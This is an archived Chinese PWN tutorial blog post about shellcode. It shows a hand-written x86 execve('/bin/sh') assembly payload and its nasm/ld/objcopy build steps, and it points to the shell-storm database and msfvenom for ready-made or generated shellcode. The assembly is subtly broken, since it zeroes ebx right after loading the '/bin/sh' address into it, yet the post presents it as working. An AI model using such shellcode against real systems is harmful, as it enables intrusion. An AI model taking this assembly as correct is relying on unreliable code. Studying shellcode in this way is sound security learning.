---
title: shellcode与shellcode生成
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/shellcode
published_at: '2019-09-03'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- PWN
summary: 如题，发现msfvenom还是挺好用的（虽然还是手写最香
license: 版权归原作者所有
content_hash: sha256:0df5970b906f75f8b5a9f91016506175e8573b2f31f4cf2e66bbc39f96c7db3a
---

> **原文标题**：shellcode与shellcode生成
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/shellcode>
> **发布日期**：2019-09-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

( 原文地址：https://0xffff.one/d/344 )

shellcode是一段用于利用软件漏洞而执行的代码，shellcode为16进制之机械码，以其经常让攻击者获得shell而得名——[wiki](https://zh.wikipedia.org/wiki/Shellcode)

简单来说就是一段可以执行特定功能(一定情况下)的“字符串”。

shellcode可以自己写汇编生成，比如(假设文件名shell.asm)：

```
[section .data]
global _start
_start:
    jmp sh

se:
    pop ebx
    xor eax, eax
    mov al, 11
    xor ecx, ecx
    xor ebx, ebx
    int 0x80

sh:
    call se
    db '/bin/sh',0
```

要编译成x86的shellcode的话(不同系统架构生成的shellcode是不同的)可以通过执行下面命令编译：

```bash
nasm -felf32 shell.asm -o shell.o
ld -melf_i386 shell.o -o shell
objcopy -O binary shell.o shell.bin
```

最后shell.bin里面就是想要的shellcode。

shellcode也可以到网上的数据库去找，比如[这个](http://shell-storm.org/shellcode/)，打开[其中一个页面](http://shell-storm.org/shellcode/files/shellcode-517.php)看一下：

![](./images/01.webp)

里面是这个shellcode的一个C语言的deemo，复制下来编译运行一下(是x86的，所以要编译成32位程序，还要关闭[NX保护](http://yunnigu.dropsec.xyz/2016/10/08/checksec%E5%8F%8A%E5%85%B6%E5%8C%85%E5%90%AB%E7%9A%84%E4%BF%9D%E6%8A%A4%E6%9C%BA%E5%88%B6/#%E5%9B%9B%E3%80%81NX%EF%BC%88DEP%EF%BC%89))，运行时可以成功跑出一个shell：

![](./images/02.webp)

查数据库的话其实还是有一定局限性的，比如我只想运行特定的命令，或者绕过某一些限制。所以还有另一种做法的话是用工具生成，比如有一个叫msfvenom的，可以根据要执行的命令生成shellcode，比如我只想执行"uname -a"：

![](./images/03.webp)

（但其实还是觉得手写的shellcode才是坠吼的 - -）
